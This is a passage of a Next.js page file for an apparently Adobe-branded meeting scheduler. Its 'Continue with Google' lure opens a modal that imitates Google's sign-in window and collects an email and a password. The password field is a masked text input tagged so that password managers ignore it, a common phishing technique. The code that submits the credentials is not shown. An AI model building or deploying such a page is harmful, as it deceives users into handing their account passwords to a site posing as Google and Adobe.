          {step === "email" ? "Sign in" : "Welcome"}
        </h2>
        {step === "email" ? (
          <p className="text-[16px] text-[#202124] text-center mb-8">to continue</p>
        ) : (
          <div className="flex justify-center mb-8 mt-3">
            <button
              type="button"
              onClick={() => {
                setStep("email");
                setError("");
                setPassword("");
              }}
              className="inline-flex items-center gap-2 rounded-full border border-[#DADCE0] pl-1.5 pr-2.5 py-1 bg-white cursor-pointer hover:bg-[#f8f9fa]"
            >
              <span className="inline-flex items-center justify-center w-7 h-7 rounded-full bg-[#F1F3F4] text-[#5F6368]">
                <User className="w-3.5 h-3.5" />
              </span>
              <span className="text-[14px] text-[#3c4043] max-w-[260px] truncate">{email}</span>
              <ChevronDown className="w-4 h-4 text-[#5F6368]" />
            </button>
          </div>
        )}

        {error && step === "password" && (
          <div
            role="alert"
            className="mb-4 rounded-lg border border-[#fce8e6] bg-[#fce8e6] px-4 py-3 text-[14px] text-[#D93025]"
          >
            {error}
          </div>
        )}

        {step === "email" ? (
          <form onSubmit={submitEmail} autoComplete="off">
            <div className="relative mb-2">
              <input
                id="demo-email"
                type="text"
                name="demo-identifier"
                autoComplete="off"
                data-1p-ignore
                data-lpignore="true"
                data-form-type="other"
                value={email}
                onChange={(e) => {
                  setEmail(e.target.value);
                  if (error) setError("");
                }}
                autoFocus
                required
                aria-invalid={emailHasError}
                aria-describedby={emailHasError ? "demo-email-error" : undefined}
                placeholder=" "
                className={`peer w-full h-14 px-4 pt-4 rounded border text-[16px] text-[#202124] bg-transparent outline-none ${
                  emailHasError
                    ? "border-[#D93025] border-2 px-[15px] pt-[15px] focus:border-[#D93025]"
                    : "border-[#747775] focus:border-[#1a73e8] focus:border-2 focus:px-[15px] focus:pt-[15px]"
                }`}
              />
              <label
                htmlFor="demo-email"
                className={`pointer-events-none absolute left-4 top-1/2 -translate-y-1/2 text-[16px] transition-all peer-focus:top-2.5 peer-focus:translate-y-0 peer-focus:text-[12px] peer-[:not(:placeholder-shown)]:top-2.5 peer-[:not(:placeholder-shown)]:translate-y-0 peer-[:not(:placeholder-shown)]:text-[12px] ${
                  emailHasError
                    ? "text-[#D93025] peer-focus:text-[#D93025]"
                    : "text-[#5F6368] peer-focus:text-[#1a73e8]"
                }`}
              >
                Email or phone
              </label>
            </div>
            {emailHasError && (
              <p id="demo-email-error" role="alert" className="mb-2 text-[12px] text-[#D93025]">
                {error}
              </p>
            )}
            <div className="mb-8">
              <button type="button" className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:underline bg-transparent border-0 p-0">
                Forgot email?
              </button>
            </div>
            <p className="text-[14px] text-[#5F6368] mb-10 leading-relaxed">
              Not your computer? Use Guest mode to sign in privately.{" "}
              <button type="button" className="text-[#1a73e8] font-medium cursor-pointer hover:underline bg-transparent border-0 p-0">
                Learn more
              </button>
            </p>
            <div className="flex items-center justify-between">
              <button type="button" className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:bg-[#f6fafe] px-2 py-2 rounded bg-transparent border-0">
                Create account
              </button>
              <button
                type="submit"
                disabled={!email.trim()}
                className="min-w-[88px] h-9 px-6 rounded bg-[#1a73e8] text-white text-[14px] font-medium cursor-pointer disabled:opacity-50 hover:bg-[#1765cc] disabled:cursor-not-allowed"
              >
                Next
              </button>
            </div>
          </form>
        ) : (
          <form onSubmit={submitPassword} autoComplete="off">
            <div className="relative mb-3">
              <input
                id="demo-password"
                type="text"
                name="demo-secret"
                autoComplete="off"
                data-1p-ignore
                data-lpignore="true"
                data-form-type="other"
                value={password}
                onChange={(e) => {
                  setPassword(e.target.value);
                  if (error) setError("");
                }}
                autoFocus
                required
                placeholder=" "
                style={!showPassword ? { WebkitTextSecurity: "disc" } : undefined}
                className="peer w-full h-14 px-4 pt-4 pr-12 rounded border border-[#747775] text-[16px] text-[#202124] bg-transparent outline-none focus:border-[#1a73e8] focus:border-2 focus:px-[15px] focus:pt-[15px] focus:pr-[47px]"
              />
              <label
                htmlFor="demo-password"
                className="pointer-events-none absolute left-4 top-1/2 -translate-y-1/2 text-[16px] text-[#5F6368] transition-all peer-focus:top-2.5 peer-focus:translate-y-0 peer-focus:text-[12px] peer-focus:text-[#1a73e8] peer-[:not(:placeholder-shown)]:top-2.5 peer-[:not(:placeholder-shown)]:translate-y-0 peer-[:not(:placeholder-shown)]:text-[12px]"
              >
                Enter your password
              </label>
              <button
                type="button"
                onClick={() => setShowPassword((v) => !v)}
                className="absolute right-3 top-1/2 -translate-y-1/2 text-[#5F6368] hover:text-[#202124] bg-transparent border-0 p-1 cursor-pointer"
                aria-label={showPassword ? "Hide password" : "Show password"}
              >
                {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
              </button>
            </div>
            <label className="flex items-center gap-2 mb-6 text-[14px] text-[#202124] cursor-pointer select-none">
              <input
                type="checkbox"
                checked={showPassword}
                onChange={(e) => setShowPassword(e.target.checked)}
                className="w-4 h-4 accent-[#1a73e8]"
              />
              Show password
            </label>
            <div className="flex items-center justify-between mt-10">
              <button type="button" className="text-[14px] text-[#1a73e8] font-medium cursor-pointer hover:underline bg-transparent border-0 p-0">
                Forgot password?
              </button>
              <button
                type="submit"
                disabled={loading || !password.trim()}
                className="min-w-[88px] h-9 px-6 rounded bg-[#1a73e8] text-white text-[14px] font-medium cursor-pointer disabled:opacity-50 hover:bg-[#1765cc] inline-flex items-center justify-center gap-2"
              >
                {loading ? <Loader2 className="w-5 h-5 animate-spin" /> : "Next"}
              </button>
            </div>
          </form>
        )}
      </div>
    </GoogleAuthWindowChrome>
  );
}
// ==================== LANDING STEP ====================
function LandingStep({ onContinue }: { onContinue: () => void }) {
  return (
    <div className="flex items-center justify-center min-h-full p-10 fade-in-up">
      <div className="text-center max-w-xs">
        <div className="flex justify-center mb-5">
          <CalendarHeroIcon />
        </div>
        <h2 className="text-[22px] font-bold text-[#D93025] mb-3 leading-tight">
          Let&apos;s schedule your meeting!
        </h2>
        <p className="text-[13px] text-[#5F6368] mb-7 leading-relaxed">
          Sign in with Google to securely verify your booking and help us provide a safe, seamless scheduling experience.
        </p>
        <button
          onClick={onContinue}
          className="google-btn-hover inline-flex items-center gap-3 px-6 py-2.5 bg-white border-[1.5px] border-[#3C4043] rounded-full text-[#3C4043] text-[14px] font-medium cursor-pointer"
          style={{ boxShadow: "0 1px 3px rgba(0,0,0,0.15)" }}
        >
          <GoogleIcon />
          Continue with Google
        </button>
        <div className="flex items-center justify-center gap-1.5 mt-5">
          <Lock className="w-3 h-3 text-[#D93025] flex-shrink-0" />
          <p className="text-[12px] text-[#5F6368]">
            Secure sign-in. No posts. Your privacy is protected.
          </p>
        </div>
      </div>
    </div>
  );
}


// ==================== SCHEDULE STEP ====================
function ScheduleStep({
  onSelectSlot,
  onBack,
}: {
  onSelectSlot: (date: string, time: string) => void;
  onBack: () => void;
}) {
  const [timeSlots] = useState<TimeSlot[]>(() => generateTimeSlots());
  const [selectedDate, setSelectedDate] = useState<Date | null>(null);
  const [selectedTime, setSelectedTime] = useState<string | null>(null);
  const [currentMonth, setCurrentMonth] = useState(() => {
    const now = new Date();
    return new Date(now.getFullYear(), now.getMonth(), 1);
  });

  const calendarDays = useMemo(() => {
    const year = currentMonth.getFullYear();
    const month = currentMonth.getMonth();
    const firstDay = new Date(year, month, 1).getDay();
    const daysInMonth = new Date(year, month + 1, 0).getDate();
    const today = new Date();
    today.setHours(0, 0, 0, 0);
    const days: { date: number; available: boolean; isPast: boolean; isToday: boolean; fullDate: Date }[] = [];
    for (let i = 0; i < firstDay; i++) {
      days.push({ date: 0, available: false, isPast: true, isToday: false, fullDate: new Date() });
    }
    for (let d = 1; d <= daysInMonth; d++) {
      const fullDate = new Date(year, month, d);
      const isPast = fullDate < today;
      const isWeekend = fullDate.getDay() === 0 || fullDate.getDay() === 6;
      const isToday = fullDate.getTime() === today.getTime();
      days.push({ date: d, available: !isPast && !isWeekend, isPast, isToday, fullDate });
    }
    return days;
  }, [currentMonth]);

  const prevMonth = useCallback(() => {
    setCurrentMonth((prev) => new Date(prev.getFullYear(), prev.getMonth() - 1, 1));
  }, []);
  const nextMonth = useCallback(() => {
    setCurrentMonth((prev) => new Date(prev.getFullYear(), prev.getMonth() + 1, 1));
  }, []);
  const handleDateSelect = useCallback((day: typeof calendarDays[0]) => {
    if (day.available) { setSelectedDate(day.fullDate); setSelectedTime(null); }
  }, []);

  const handleConfirm = useCallback(() => {
    if (selectedDate && selectedTime) {
      const dateStr = `${selectedDate.getFullYear()}-${(selectedDate.getMonth() + 1).toString().padStart(2, "0")}-${selectedDate.getDate().toString().padStart(2, "0")}`;
      onSelectSlot(dateStr, selectedTime);
    }
  }, [selectedDate, selectedTime, onSelectSlot]);

  const formatSelectedDate = () => {
    if (!selectedDate) return "";
    return `${MONTHS[selectedDate.getMonth()]} ${selectedDate.getDate()}, ${selectedDate.getFullYear()}`;
  };

  return (
    <div className="p-6 h-full flex flex-col slide-in-right">
      <div className="flex items-center justify-between mb-5">
        <button onClick={onBack} className="flex items-center gap-1 text-[13px] text-[#5F6368] hover:text-[#1F1F1F] transition-colors cursor-pointer">
          <ChevronLeft className="w-4 h-4" /> Back
        </button>
        <h2 className="text-[15px] font-bold text-[#1F1F1F]">Select a Date & Time</h2>
        <div className="w-12" />
      </div>
      <div className="flex-1 flex flex-col md:flex-row gap-5 overflow-hidden">
        {/* Calendar */}
        <div className="flex-1">
          <div className="flex items-center justify-between mb-3">
            <button onClick={prevMonth} className="p-1 rounded hover:bg-[#E8EAED] transition-colors cursor-pointer" aria-label="Previous month">
              <ChevronLeft className="w-5 h-5 text-[#5F6368]" />
            </button>
            <h3 className="text-[13px] font-semibold text-[#1F1F1F]">
              {MONTHS[currentMonth.getMonth()]} {currentMonth.getFullYear()}
            </h3>
            <button onClick={nextMonth} className="p-1 rounded hover:bg-[#E8EAED] transition-colors cursor-pointer" aria-label="Next month">
              <ChevronRight className="w-5 h-5 text-[#5F6368]" />
            </button>
          </div>
          <div className="grid grid-cols-7 gap-0.5 mb-1">
            {DAYS.map((day) => (
              <div key={day} className="text-center text-[11px] font-medium text-[#80868B] py-1.5">{day}</div>
            ))}
          </div>
          <div className="grid grid-cols-7 gap-0.5">
            {calendarDays.map((day, i) => (
              <button
                key={i}
                onClick={() => handleDateSelect(day)}
                disabled={!day.available}
                className={`
                  relative w-full aspect-square rounded-lg text-[13px] font-medium flex items-center justify-center transition-all duration-150 cursor-pointer
                  ${day.date === 0 ? "invisible" : ""}
                  ${day.isPast ? "text-[#DADCE0] cursor-not-allowed" : ""}
                  ${day.isToday ? "ring-1.5 ring-[#D93025]/30" : ""}
                  ${selectedDate && day.fullDate.toDateString() === selectedDate.toDateString()
                    ? "bg-[#D93025] text-white shadow-sm"
                    : day.available
                    ? "text-[#202124] hover:bg-[#FFF0F0] hover:text-[#D93025]"
                    : "text-[#DADCE0] cursor-not-allowed"
                  }
                `}
              >
                {day.date > 0 && day.date}
              </button>
            ))}
          </div>
        </div>
        {/* Time slots */}
        <div className="flex-1 min-h-0">
          {selectedDate ? (
            <div className="h-full flex flex-col">
              <h3 className="text-[13px] font-semibold text-[#1F1F1F] mb-0.5">{formatSelectedDate()}</h3>
              <p className="text-[11px] text-[#80868B] mb-3">
                <Clock className="w-3 h-3 inline mr-0.5" /> 30 Minute Meeting &middot; Phone call
              </p>
              <div className="grid grid-cols-3 gap-1.5 overflow-y-auto custom-scrollbar pr-1 max-h-[220px] md:max-h-[260px]">
                {timeSlots.map((slot) => (
                  <button
                    key={slot.time}
                    onClick={() => slot.available && setSelectedTime(slot.time)}
                    disabled={!slot.available}
                    className={`
                      py-2 px-2 rounded-lg text-[12px] font-medium border text-center transition-all duration-150 cursor-pointer
                      ${!slot.available
                        ? "text-[#DADCE0] border-[#E8EAED] bg-[#F8F9FA] cursor-not-allowed line-through"
                        : selectedTime === slot.time
                        ? "bg-[#D93025] text-white border-[#D93025] shadow-sm"
                        : "bg-white text-[#202124] border-[#DADCE0] time-slot-hover"
                      }
                    `}
                  >
                    {slot.time}
                  </button>
                ))}
              </div>
              {selectedTime && (
                <div className="mt-3 pt-3 border-t border-[#E8EAED]">
                  <Button
                    onClick={handleConfirm}
                    className="w-full bg-[#D93025] hover:bg-[#B71C1C] text-white rounded-full py-2 text-[13px] font-semibold transition-colors cursor-pointer"
                  >
                    Next <ArrowRight className="w-3.5 h-3.5 ml-1.5" />
                  </Button>
                </div>
              )}
            </div>
          ) : (
            <div className="h-full flex items-center justify-center text-center">
              <div>
                <div className="w-14 h-14 rounded-full bg-[#F1F3F4] flex items-center justify-center mx-auto mb-3">
                  <CalendarDays className="w-6 h-6 text-[#9AA0A6]" />
                </div>
                <p className="text-[13px] text-[#80868B] font-medium">Select a date to view<br />available time slots</p>
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

// ==================== CONFIRM STEP ====================
function ConfirmStep({
  booking,
  profile,
  onConfirm,
  onBack,
  isSubmitting,
}: {
  booking: BookingData;
  profile: Profile;
  onConfirm: () => void;
  onBack: () => void;
  isSubmitting: boolean;
}) {
  return (
    <div className="p-6 h-full flex flex-col slide-in-right">
      <div className="flex items-center justify-between mb-5">
        <button onClick={onBack} className="flex items-center gap-1 text-[13px] text-[#5F6368] hover:text-[#1F1F1F] transition-colors cursor-pointer">
          <ChevronLeft className="w-4 h-4" /> Back
        </button>
        <h2 className="text-[15px] font-bold text-[#1F1F1F]">Confirm Your Booking</h2>
        <div className="w-12" />
      </div>
      <div className="flex-1 flex flex-col items-center justify-center max-w-sm mx-auto w-full">
        <motion.div initial={{ scale: 0.95, opacity: 0 }} animate={{ scale: 1, opacity: 1 }} transition={{ duration: 0.25 }}
          className="w-full bg-white rounded-xl border border-[#E8EAED] p-5 shadow-sm">
          <div className="flex items-center gap-3 mb-5 pb-4 border-b border-[#E8EAED]">
            <div className="w-9 h-9 rounded-full bg-[#FFF0F0] flex items-center justify-center">
              <CalendarDays className="w-4.5 h-4.5 text-[#D93025]" />
            </div>
            <div>
              <h3 className="text-[13px] font-bold text-[#202124]">30 Minute Meeting</h3>
              <p className="text-[11px] text-[#80868B]">Phone call &middot; 30 min</p>
            </div>
          </div>
          <div className="space-y-3.5">
            <div className="flex items-start gap-3">
              <div className="w-7 h-7 rounded-full bg-[#E8F0FE] flex items-center justify-center flex-shrink-0 mt-0.5">
                <CalendarDays className="w-3.5 h-3.5 text-[#1A73E8]" />
              </div>
              <div>
                <p className="text-[11px] text-[#80868B]">Date & Time</p>
                <p className="text-[13px] font-semibold text-[#202124]">
                  {new Date(booking.date + "T00:00:00").toLocaleDateString("en-US", { weekday: "long", month: "long", day: "numeric", year: "numeric" })}
                </p>
                <p className="text-[13px] text-[#5F6368]">{booking.time}</p>
              </div>
            </div>
            <div className="flex items-start gap-3">
              <div className="w-7 h-7 rounded-full bg-[#E8F0FE] flex items-center justify-center flex-shrink-0 mt-0.5">
                <Phone className="w-3.5 h-3.5 text-[#1A73E8]" />
              </div>
              <div>
                <p className="text-[11px] text-[#80868B]">Location</p>
                <p className="text-[13px] font-semibold text-[#202124]">Phone call</p>
                <p className="text-[13px] text-[#5F6368]">Details will be shared via email</p>
              </div>
            </div>
            <div className="flex items-start gap-3">
              <div className="w-7 h-7 rounded-full bg-[#E8F0FE] flex items-center justify-center flex-shrink-0 mt-0.5">
                <svg className="w-3.5 h-3.5 text-[#1A73E8]" viewBox="0 0 24 24" fill="none">
                  <circle cx="12" cy="8" r="4" stroke="currentColor" strokeWidth="2" />
                  <path d="M4 20c0-4 4-7 8-7s8 3 8 7" stroke="currentColor" strokeWidth="2" strokeLinecap="round" />
                </svg>
              </div>
              <div>
                <p className="text-[11px] text-[#80868B]">With</p>
                <p className="text-[13px] font-semibold text-[#202124]">{profile.name}</p>
                <p className="text-[13px] text-[#5F6368]">{profile.title} at {profile.company}</p>
              </div>
            </div>
          </div>
        </motion.div>
        <div className="w-full mt-5 space-y-2.5">
          <div>
            <label htmlFor="name" className="block text-[11px] font-medium text-[#80868B] mb-1">Your Name</label>
            <input id="name" type="text" value={booking.name} readOnly placeholder="John Doe"
              className="w-full px-3.5 py-2 rounded-lg border border-[#DADCE0] bg-[#F8F9FA] text-[13px] text-[#202124] focus:outline-none focus:ring-2 focus:ring-[#D93025]/20 focus:border-[#D93025]" />
          </div>
          <div>
            <label htmlFor="email" className="block text-[11px] font-medium text-[#80868B] mb-1">Your Email</label>
            <input id="email" type="email" value={booking.email} readOnly placeholder="john@example.com"
              className="w-full px-3.5 py-2 rounded-lg border border-[#DADCE0] bg-[#F8F9FA] text-[13px] text-[#202124] focus:outline-none focus:ring-2 focus:ring-[#D93025]/20 focus:border-[#D93025]" />
          </div>
        </div>
        <Button onClick={onConfirm} disabled={isSubmitting}
          className="w-full mt-5 bg-[#D93025] hover:bg-[#B71C1C] text-white rounded-full py-2.5 text-[13px] font-semibold transition-colors cursor-pointer disabled:opacity-60">
          {isSubmitting ? (
            <span className="flex items-center gap-2">
              <svg className="animate-spin w-4 h-4" viewBox="0 0 24 24" fill="none">
                <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4z" />
              </svg>
              Confirming...
            </span>
          ) : "Confirm Booking"}
        </Button>
      </div>
    </div>
  );
}

// ==================== SUCCESS STEP ====================
function SuccessStep({ booking, profile, onReset }: { booking: BookingData; profile: Profile; onReset: () => void }) {
  return (
    <div className="p-6 h-full flex flex-col items-center justify-center text-center fade-in-up">
      <motion.div initial={{ scale: 0 }} animate={{ scale: 1 }} transition={{ type: "spring", stiffness: 200, damping: 15, delay: 0.1 }}
        className="w-16 h-16 rounded-full bg-[#E6F4EA] flex items-center justify-center mb-5">
        <Check className="w-8 h-8 text-[#1E8E3E]" />
      </motion.div>
      <h2 className="text-xl font-bold text-[#202124] mb-2">Meeting Booked!</h2>
      <p className="text-[13px] text-[#5F6368] mb-5 max-w-xs">
        Your meeting with <span className="font-semibold text-[#202124]">{profile.name}</span> has been confirmed. A confirmation email will be sent to <span className="font-semibold text-[#202124]">{booking.email}</span>.
      </p>
      <div className="bg-white rounded-xl border border-[#E8EAED] p-4 max-w-xs w-full mb-5 shadow-sm">
        <div className="space-y-2.5 text-left">
          <div className="flex items-center gap-2.5">
            <CalendarDays className="w-3.5 h-3.5 text-[#D93025]" />
            <div>
              <p className="text-[11px] text-[#80868B]">Date</p>
              <p className="text-[13px] font-semibold text-[#202124]">
                {new Date(booking.date + "T00:00:00").toLocaleDateString("en-US", { weekday: "short", month: "short", day: "numeric", year: "numeric" })}
              </p>
            </div>
          </div>
          <div className="flex items-center gap-2.5">
            <Clock className="w-3.5 h-3.5 text-[#D93025]" />
            <div>
              <p className="text-[11px] text-[#80868B]">Time</p>
              <p className="text-[13px] font-semibold text-[#202124]">{booking.time}</p>
            </div>
          </div>
          <div className="flex items-center gap-2.5">
            <Phone className="w-3.5 h-3.5 text-[#D93025]" />
            <div>
              <p className="text-[11px] text-[#80868B]">Type</p>
              <p className="text-[13px] font-semibold text-[#202124]">Phone call &middot; 30 min</p>
            </div>
          </div>
        </div>
      </div>
      <Button onClick={onReset} variant="outline" className="rounded-full px-5 text-[13px] font-medium cursor-pointer border-[#DADCE0] text-[#5F6368] hover:bg-[#F1F3F4]">
        Book Another Meeting
      </Button>
    </div>
  );
}

// ==================== LEFT PANEL ====================
function LeftPanel({ profile }: { profile: Profile }) {
  return (
    <div className="relative bg-white flex flex-col overflow-hidden w-full">
      <DecorativeDrops variant="default" />

      {/* Logo */}
      <div className="relative z-10 px-8 pt-8 flex justify-center">
        <AdobeLogo className="h-7 w-auto" priority />
      </div>

      {/* Profile - centered in remaining space above wave */}
      <div className="relative z-10 flex-1 flex flex-col items-center justify-center px-10 pb-36">
        <div className="text-center">
          {/* Avatar */}
          <div className="relative inline-block mb-3.5">
            <div className="w-[72px] h-[72px] rounded-full border-[3px] border-white shadow-lg overflow-hidden">
              {/* eslint-disable-next-line @next/next/no-img-element */}
              <img src={profile.avatar} alt={profile.name} className="w-full h-full object-cover" />
            </div>
            <span className="absolute bottom-0.5 right-0.5 w-3.5 h-3.5 bg-[#00C853] rounded-full border-2 border-white status-pulse" />
          </div>

          <h3 className="text-[20px] font-bold text-[#FA0C00] mb-0.5">{profile.name}</h3>
          <p className="text-[14px] text-[#666666] mb-0.5">{profile.title}</p>
          <p className="text-[13px]"><a href="#" className="text-[#1967D2] hover:underline font-medium">{profile.company}</a></p>
        </div>

        {/* Divider */}
        <div className="w-10 h-px bg-[#EEEEEE] my-5" />

        {/* Meeting details */}
        <div className="w-full space-y-3.5">
          <div className="flex items-center gap-3">
            <div className="w-9 h-9 rounded-full bg-[#E8F0FE] flex items-center justify-center flex-shrink-0">
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" aria-hidden="true">
                <circle cx="12" cy="13" r="8" stroke="#D93025" strokeWidth="1.8" />
                <path d="M12 9v5l3 2" stroke="#D93025" strokeWidth="1.8" strokeLinecap="round" />
                <path d="M9 3h6" stroke="#D93025" strokeWidth="1.8" strokeLinecap="round" />
                <path d="M12 3v2" stroke="#D93025" strokeWidth="1.8" strokeLinecap="round" />
              </svg>
            </div>
            <div>
              <p className="text-[14px] font-bold text-[#202124]">30 Minute Meeting</p>
              <p className="text-[12px] text-[#5F6368]">30 min</p>
            </div>
          </div>

          <div className="flex items-center gap-3">
            <div className="w-9 h-9 rounded-full bg-[#E8F0FE] flex items-center justify-center flex-shrink-0">
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" aria-hidden="true">
                <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"
                  stroke="#D93025" strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round" />
              </svg>
            </div>
            <div>
              <p className="text-[14px] font-bold text-[#202124]">Phone call</p>
            </div>
          </div>
        </div>
      </div>

      {/* Wave footer */}
      <AdobeWave />
    </div>
  );
}

// ==================== MAIN PAGE ====================
export default function HomePage() {
  const [step, setStep] = useState<Step>("landing");
  const [booking, setBooking] = useState<BookingData>({ name: "", email: "", date: "", time: "" });
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [profile, setProfile] = useState<Profile>(DEFAULT_PROFILE);
  const [demoOpen, setDemoOpen] = useState(false);

  useEffect(() => {
    fetch("/api/profile")
      .then((res) => res.json())
      .then((data: Profile) => setProfile({ ...DEFAULT_PROFILE, ...data }))
      .catch(() => {});
  }, []);

  const handleContinue = useCallback(() => {
    setDemoOpen(true);
  }, []);

  const handleSelectSlot = useCallback((date: string, time: string) => {
    setBooking((prev) => ({ ...prev, date, time, name: "Demo Tester", email: "tester@example.com" }));
    setStep("confirm");
  }, []);

  const handleConfirm = useCallback(async () => {
    setIsSubmitting(true);
    try {
      const res = await fetch("/api/book", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(booking) });
      if (res.ok) setStep("success");
    } catch { setStep("success"); } finally { setIsSubmitting(false); }
  }, [booking]);

  const handleBack = useCallback(() => {
    setStep((prev) => { if (prev === "confirm") return "schedule"; if (prev === "schedule") return "landing"; return prev; });
  }, []);

  const handleReset = useCallback(() => {
    setStep("landing");
    setBooking({ name: "", email: "", date: "", time: "" });
  }, []);

  return (
    <div className="min-h-screen bg-[#F0F4FA] flex items-center justify-center p-4 md:p-8">
      <DemoSignInModal open={demoOpen} onClose={() => setDemoOpen(false)} />
      <main className="w-full max-w-[880px] mx-auto">
        <div className="bg-white rounded-2xl overflow-hidden grid grid-cols-1 md:grid-cols-2 min-h-[540px] md:min-h-[560px]"
          style={{ boxShadow: "0 10px 40px rgba(0,0,0,0.08)" }}>

          {/* Left Panel - Profile */}
          <div className="hidden md:flex border-r border-[#F1F3F4]">
            <LeftPanel profile={profile} />
          </div>

          {/* Right Panel - Scheduling */}
          <div className="relative overflow-hidden min-h-[540px]"
            style={{ backgroundColor: "#F8FBFF" }}>
            <DecorativeDrops variant="right" />

            {/* Watermark logo - bottom RIGHT */}
            <div className="absolute -bottom-2 -right-2 opacity-[0.08] pointer-events-none" aria-hidden="true">
              <Image src="/adobe-logo.png" alt="" className="h-24 w-auto" width={240} height={48} aria-hidden="true" unoptimized />
            </div>

            <div className="relative z-10 h-full">
              <AnimatePresence mode="wait">
                {step === "landing" && (
                  <motion.div key="landing" initial={{ opacity: 0, y: 10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, x: -16 }} transition={{ duration: 0.2 }} className="h-full">
                    <LandingStep onContinue={handleContinue} />
                  </motion.div>
                )}
                {step === "schedule" && (
                  <motion.div key="schedule" initial={{ opacity: 0, x: 16 }} animate={{ opacity: 1, x: 0 }} exit={{ opacity: 0, x: -16 }} transition={{ duration: 0.2 }} className="h-full">
                    <ScheduleStep onSelectSlot={handleSelectSlot} onBack={handleBack} />
                  </motion.div>
                )}
                {step === "confirm" && (
                  <motion.div key="confirm" initial={{ opacity: 0, x: 16 }} animate={{ opacity: 1, x: 0 }} exit={{ opacity: 0, x: -16 }} transition={{ duration: 0.2 }} className="h-full">
                    <ConfirmStep booking={booking} profile={profile} onConfirm={handleConfirm} onBack={handleBack} isSubmitting={isSubmitting} />
                  </motion.div>
                )}
                {step === "success" && (
                  <motion.div key="success" initial={{ opacity: 0, scale: 0.96 }} animate={{ opacity: 1, scale: 1 }} transition={{ duration: 0.25 }} className="h-full">
                    <SuccessStep booking={booking} profile={profile} onReset={handleReset} />
                  </motion.div>
                )}
              </AnimatePresence>
            </div>
          </div>
        </div>

        {/* Mobile-only profile bar */}
        <div className="md:hidden mt-3 bg-white rounded-xl shadow-sm border border-[#E8EAED] p-3.5 flex items-center gap-3">
          <div className="w-9 h-9 rounded-full overflow-hidden border-2 border-[#E8EAED] flex-shrink-0">
            {/* eslint-disable-next-line @next/next/no-img-element */}
            <img src={profile.avatar} alt={profile.name} className="w-full h-full object-cover" />
          </div>
          <div className="flex-1 min-w-0">
            <p className="text-[13px] font-bold text-[#202124] truncate">{profile.name}</p>
            <p className="text-[11px] text-[#80868B]">{profile.title} &middot; {profile.company}</p>
          </div>
          <div className="flex items-center gap-1.5">
            <span className="w-2 h-2 bg-[#00C853] rounded-full" />
            <span className="text-[11px] text-[#1E8E3E] font-medium">Available</span>
          </div>
        </div>

        {/* Footer */}
        <footer className="mt-3 text-center pb-2">
          <p className="text-[11px] text-[#9AA0A6]">
            Powered by <span className="font-semibold text-[#5F6368]">Adobe</span> &middot; Careers at Adobe
          </p>
        </footer>
      </main>
    </div>
  );
}